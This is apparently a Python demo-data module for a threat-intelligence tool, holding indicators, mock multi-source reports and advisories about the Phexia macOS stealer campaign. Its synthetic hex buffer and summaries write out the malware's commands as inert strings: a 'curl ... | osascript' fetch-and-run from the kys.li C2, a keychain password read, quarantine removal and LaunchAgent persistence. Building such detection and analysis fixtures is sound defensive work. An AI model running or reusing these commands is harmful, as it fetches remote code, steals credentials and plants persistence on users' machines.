"""Realistic fallback / demonstration data for the Phexia macOS campaign case.

Used automatically whenever:
- The analyst activates Demo Mode ("Carregar Case Real (Phexia macOS)"), OR
- External API keys are not configured / APIs are rate-limited or unreachable.

SECURITY NOTE:
The synthetic binary buffer in `build_phexia_demo_buffer()` contains ONLY
non-executable header magic bytes and ASCII text strings documented in public
CTI reports on Phexia (zero real malware instructions or payloads).
"""

from __future__ import annotations

PHEXIA_SHA256 = "7a8fc48ce4df4448b91a1e6b66410cca6993ac072cb12860b9cfa6438b25ed8e"
PHEXIA_SHA1 = "d3d6e3d46efda4762a63747f448ac32c6294a6ef"
PHEXIA_MD5 = "4e054db5ce4e7c2227fe1ea892b90076"
PHEXIA_DOMAIN = "kys.li"
PHEXIA_TELEGRAM_URL = "https://t.me/phefuckxiabot"
PHEXIA_STEAM_URL = "https://steamcommunity.com/id/phefuckxia"

PHEXIA_INDICATORS = {
    PHEXIA_SHA256,
    PHEXIA_SHA1,
    PHEXIA_MD5,
    PHEXIA_DOMAIN,
    "kys[.]li",
    PHEXIA_TELEGRAM_URL,
    "t.me/phefuckxiabot",
    PHEXIA_STEAM_URL,
    "steamcommunity.com/id/phefuckxia",
    "https://kys.li/api.php?check=1",
    "https://kys.li/get.php?oid=9e410d7320e53cfa145597824b9f6060",
}


def is_phexia_indicator(normalized_value: str) -> bool:
    """Return True if the normalized IOC matches the pre-loaded Phexia macOS case."""
    val = normalized_value.strip().lower()
    if val in PHEXIA_INDICATORS:
        return True
    return any(
        token in val
        for token in (
            PHEXIA_SHA256,
            PHEXIA_MD5,
            "kys.li",
            "phefuckxia",
            "gfskjsnghdjsvuxj",
        )
    )


def get_phexia_consensus_fallback(ioc_value: str, ioc_type: str) -> list[dict]:
    """Return realistic fallback source reports for Case 2 (4/4 independent sources)."""
    is_hash = ioc_type in {"SHA-256", "MD5", "SHA-1"}

    vt_summary = (
        "32/63 motores AV sinalizaram o binário Mach-O Universal como malicioso "
        "(Ikarus: Trojan-Spy.OSX.Phexia, ESET: OSX/PSW.Agent.FO, "
        "BitDefender: Trojan.MAC.Stealer.130, Kaspersky: HEUR:Trojan-Dropper.OSX.Agent.v). "
        "Rótulo agregado: trojan.stealer/phebot."
        if is_hash
        else (
            "14/92 engines sinalizaram a infraestrutura C2/Dead Drop (reputation: -13). "
            "Passive DNS histórico aponta Cloudflare (104.21.56.120) -> OVH (54.38.220.85, 94.23.162.163) "
            "com amostras correlacionadas Phexia/AMOS."
        )
    )

    return [
        {
            "source": "VirusTotal v3",
            "reported": True,
            "data_mode": "DEMO",
            "confidence_label": "Alta (32/63 AVs)" if is_hash else "Alta (14/92 engines)",
            "detections": 32 if is_hash else 14,
            "total_engines": 63 if is_hash else 92,
            "community_reports": 32 if is_hash else 14,
            "malware_family": "Phexia (trojan.stealer/phebot)",
            "tags": ["macho", "phexia", "stealer", "macos", "clickfix", "phebot", "ad-hoc-signed"],
            "first_seen": "2025-10-27 UTC",
            "summary": vt_summary,
            "reference_url": (
                f"https://www.virustotal.com/gui/file/{PHEXIA_SHA256}"
                if is_hash
                else f"https://www.virustotal.com/gui/domain/{PHEXIA_DOMAIN}"
            ),
            "note": "Fallback realista baseado na telemetria real da amostra Phexia.",
        },
        {
            "source": "ThreatFox (abuse.ch)",
            "reported": True,
            "data_mode": "DEMO",
            "confidence_label": "Alta (Confiança 100%)",
            "detections": 4,
            "total_engines": None,
            "community_reports": 4,
            "malware_family": "Phexia / AtomicStealer (AMOS)",
            "tags": ["phexia", "macos", "clickfix", "dead-drop", "kys.li", "phefuckxiabot"],
            "first_seen": "2025-10-27 UTC",
            "summary": (
                "IOCs de C2 e Dead Drop associados à campanha Phexia MaaS: "
                "t[.]me/phefuckxiabot resolvendo para kys[.]li (/api.php?check=1 e /get.php?oid=<BuildTXD>) "
                "e fallback em steamcommunity[.]com/id/phefuckxia."
            ),
            "reference_url": f"https://threatfox.abuse.ch/browse.php?search=ioc%3A{PHEXIA_DOMAIN}",
            "note": "Fallback realista (configure ABUSECH_AUTH_KEY para consulta ao vivo).",
        },
        {
            "source": "URLhaus (abuse.ch)",
            "reported": True,
            "data_mode": "DEMO",
            "confidence_label": "Confirmado (Payload / C2)",
            "detections": 3,
            "total_engines": None,
            "community_reports": 3,
            "malware_family": "Phexia Loader / macOS Stealer",
            "tags": ["macos", "macho", "phexia", "clickfix", "osascript", "kys.li"],
            "first_seen": "2025-12-18 UTC",
            "summary": (
                "Infraestrutura de entrega de 2º estágio fileless (curl ... | osascript) "
                "e scripts correlacionados (src.php, 2.txt) hospedados sob kys[.]li "
                "com distribuição via páginas falsas ClickFix."
            ),
            "reference_url": f"https://urlhaus.abuse.ch/host/{PHEXIA_DOMAIN}/",
            "note": "Fallback realista (configure ABUSECH_AUTH_KEY para consulta ao vivo).",
        },
        {
            "source": "AlienVault OTX",
            "reported": True,
            "data_mode": "DEMO",
            "confidence_label": "Confirmado (5 Pulses)",
            "detections": 5,
            "total_engines": None,
            "community_reports": 5,
            "malware_family": "Phexia / ClickFix macOS",
            "tags": ["phexia", "clickfix", "etherhiding", "macos-stealer", "launchagent", "dead-drop"],
            "first_seen": "2025-11-04 UTC",
            "summary": (
                "Presente em 5 pulses públicos da comunidade CTI correlacionando o loader Mach-O "
                "Phexia (assinatura ad-hoc, LaunchAgent com.test.simple) às ondas ClickFix e "
                "evolução de Dead Drop Resolver (Telegram/Steam -> Polygon EtherHiding)."
            ),
            "reference_url": (
                f"https://otx.alienvault.com/indicator/file/{PHEXIA_SHA256}"
                if is_hash
                else f"https://otx.alienvault.com/indicator/domain/{PHEXIA_DOMAIN}"
            ),
            "note": "Fallback realista (configure OTX_API_KEY para consulta ao vivo).",
        },
    ]


PHEXIA_CAMPAIGN_ADVISORIES = [
    {
        "campaign_name": "Phexia macOS MaaS (ClickFix / Dead Drop -> EtherHiding)",
        "threat_actor_ecosystem": "Operadores e afiliados Phexia MaaS (sobreposição operacional com ecossistema Atomic Stealer / AMOS)",
        "severity": "CRÍTICA",
        "confidence": "Alta (ICD 203 / Admiralty B2)",
        "summary": (
            "Campanha direcionada a endpoints macOS (Intel x86_64 e Apple Silicon arm64) entregue "
            "predominantemente via engenharia social ClickFix (falsos CAPTCHAs/atualizações induzindo "
            "execução no Terminal). O loader Mach-O fecha o Terminal (killall Terminal), instala "
            "persistência via LaunchAgent (~/Library/LaunchAgents/com.test.simple.plist -> "
            "~/Library/gfskjsnghdjsvuxj), consulta Dead Drop Resolvers no Telegram (t[.]me/phefuckxiabot) "
            "e Steam (steamcommunity[.]com/id/phefuckxia) para obter o C2 (kys[.]li) e executa o 2º "
            "estágio infostealer de forma fileless (curl ... | osascript). Evoluções em 2026 migraram "
            "o Dead Drop para smart contracts Polygon (EtherHiding)."
        ),
        "keywords": [
            "phexia",
            "phebot",
            "phefuckxiabot",
            "phefuckxia",
            "clickfix",
            "etherhiding",
            "kys.li",
            "gfskjsnghdjsvuxj",
            "buildtxd",
            "com.test.simple",
            "atomicstealer",
            "amos",
            PHEXIA_SHA256,
            PHEXIA_MD5,
        ],
        "references": [
            {
                "source": "Objective-See — The Mac Malware of 2025",
                "title": "Documentação técnica do loader Phexia (BuildTXD, t.me/phefuckxiabot, LaunchAgent gfskjsnghdjsvuxj)",
                "url": "https://objective-see.org/blog.html",
                "published": "2026-01",
            },
            {
                "source": "WithSecure Labs",
                "title": "Inside Phexia: A macOS malware delivered through ClickFix & evolução EtherHiding (Polygon)",
                "url": "https://labs.withsecure.com/publications",
                "published": "2026-05",
            },
            {
                "source": "MalwareBazaar (abuse.ch)",
                "title": f"Sample {PHEXIA_SHA256[:16]}... (apps / Mach-O Universal, reporter smica83)",
                "url": f"https://bazaar.abuse.ch/sample/{PHEXIA_SHA256}/",
                "published": "2025-10-27",
            },
            {
                "source": "Hatching Triage Sandbox",
                "title": "Behavioral Report 260925-sn4edsfb35 — Score 10/10 (family: phexia)",
                "url": "https://tria.ge/260925-sn4edsfb35",
                "published": "2026-09-25",
            },
            {
                "source": "Nextron Systems (VALHALLA / THOR)",
                "title": "YARA Signature MAL_MacOS_Downloader_Feb26 (C2 API /api.php?check=1 & /get.php?oid=)",
                "url": "https://valhalla.nextron-systems.com/",
                "published": "2026-02",
            },
        ],
    },
    {
        "campaign_name": "ClickFix / Fake CAPTCHA Social Engineering Ecosystem",
        "threat_actor_ecosystem": "Multi-actor Access-as-a-Service (AaaS) visando Windows e macOS",
        "severity": "ALTA",
        "confidence": "Alta",
        "summary": (
            "Técnica de acesso inicial em larga escala que apresenta verificações falsas de navegador "
            "ou CAPTCHA instruindo a vítima a copiar um comando da área de transferência e colar no "
            "Terminal (macOS) ou Win+R (Windows), contornando controles de quarentena do navegador."
        ),
        "keywords": ["clickfix", "captcha", "terminal", "osascript", "xattr", "quarantine", "stealer"],
        "references": [
            {
                "source": "BleepingComputer",
                "title": "ClickFix campaigns expanding to macOS infostealers via Terminal copy-paste lures",
                "url": "https://www.bleepingcomputer.com/tag/clickfix/",
                "published": "2025-2026",
            },
            {
                "source": "The Hacker News",
                "title": "macOS Infostealers Adopt ClickFix and Dead Drop Resolvers to Evade Takedowns",
                "url": "https://thehackernews.com/",
                "published": "2025-2026",
            },
        ],
    },
]


def get_phexia_malwarebazaar_metadata() -> dict:
    """Return realistic MalwareBazaar sample metadata for the Phexia Mach-O loader."""
    return {
        "sha256_hash": PHEXIA_SHA256,
        "sha1_hash": PHEXIA_SHA1,
        "md5_hash": PHEXIA_MD5,
        "file_name": "apps",
        "file_size": 101536,
        "file_type": "macho",
        "file_type_mime": "application/x-mach-binary",
        "architecture": "Universal Fat Binary Mach-O (x86_64 + arm64)",
        "code_signature": "Ad-hoc self-signed (TeamIdentifier: not set)",
        "cdhash": "05500000f2400da6dc207cb3a1bd44e20b2e12ba",
        "signing_identifier": "9e410d7320e53cfa145597824b9f6060UBF-55554944d1782379f5233c60914e582ab6e79e25",
        "ssdeep": "96:dwpqXsyieRzG9b6SBDB7kr9OLHy5iDUyy5AAKj3hpkhyieRzG9b6SBDB7kr9OLDr:dh7SBJksLHywzyaF3vR7SBJksLDyuy8",
        "tlsh": "T1DEA3842947186572C18CCB3941D65317B223F28A4AE2961F77CCD12CBF86398BA70D5F",
        "signature": "Phexia",
        "reporter": "smica83",
        "first_seen": "2025-10-27 14:22:09 UTC",
        "delivery_method": "ClickFix / Web Download (Terminal copy-paste)",
        "tags": ["macho", "macos", "Phexia", "stealer", "clickfix", "LaunchAgent"],
        "reference_url": f"https://bazaar.abuse.ch/sample/{PHEXIA_SHA256}/",
    }


def build_phexia_demo_buffer() -> bytes:
    """Build a completely SAFE, non-executable synthetic byte buffer in memory.

    Mimics the layout of read-only metadata and ASCII strings documented in the
    Phexia Mach-O static analysis report so evaluators can test the Hex/ASCII
    viewer and suspicious string highlighter offline without downloading live malware.
    """
    segments: list[bytes] = [
        # Synthetic Fat Mach-O magic header (CA FE BA BE) + architecture table placeholders (non-executable)
        bytes.fromhex(
            "cafebabe00000002010000070000000300004000000084000000000e"
            "0100000c000000000000c00000008c900000000e"
        ),
        b"\x00" * 24,
        # Synthetic Mach-O 64-bit magic marker (CF FA ED FE) & section labels
        bytes.fromhex("cffaedfe07000001030000000200000010000000000600008500200000000000"),
        b"__TEXT\x00\x00__cstring\x00\x00\x00\x00\x00\x00\x00",
        b"\x00" * 16,
        # Process evasion (ClickFix Terminal close)
        b"sh -c killall Terminal\x00\x00\x00\x00",
        b"xattr -d com.apple.quarantine ./apps\x00\x00\x00\x00",
        b"\x00" * 16,
        # Dead Drop Resolvers (Telegram + Steam)
        b"https://t.me/phefuckxiabot\x00\x00\x00\x00\x00\x00",
        b"https://steamcommunity.com/id/phefuckxia\x00\x00\x00\x00\x00\x00",
        b"\x00" * 16,
        # Resolved C2 & API endpoints
        b"https://kys.li/api.php?check=1\x00\x00",
        b"https://kys.li/get.php?oid=BuildTXD\x00\x00\x00\x00\x00",
        b"BuildTXD=9e410d7320e53cfa145597824b9f6060\x00\x00\x00",
        b"\x00" * 16,
        # Persistence via LaunchAgent & hidden script
        b"~/Library/LaunchAgents/com.test.simple.plist\x00\x00\x00\x00",
        b"launchctl load ~/Library/LaunchAgents/com.test.simple.plist\x00",
        b"/Users/victim/Library/gfskjsnghdjsvuxj\x00\x00",
        b"<string>com.test.simple</string>\x00\x00\x00\x00",
        b"\x00" * 16,
        # Fileless Stage 2 execution via curl | osascript + credential access
        b"curl -fsSL https://kys.li/get.php?oid=9e410d7320e53cfa145597824b9f6060 | osascript\x00\x00\x00",
        b"osascript -e 'do shell script \"security find-generic-password\"'\x00\x00",
        b"\x00" * 16,
        # Ad-hoc signing identifier marker
        b"9e410d7320e53cfa145597824b9f6060UBF-55554944d1782379f5233c60914e582ab6e79e25\x00\x00",
        b"__LINKEDIT\x00\x00\x00\x00\x00\x00",
        b"\x00" * 32,
    ]
    return b"".join(segments)
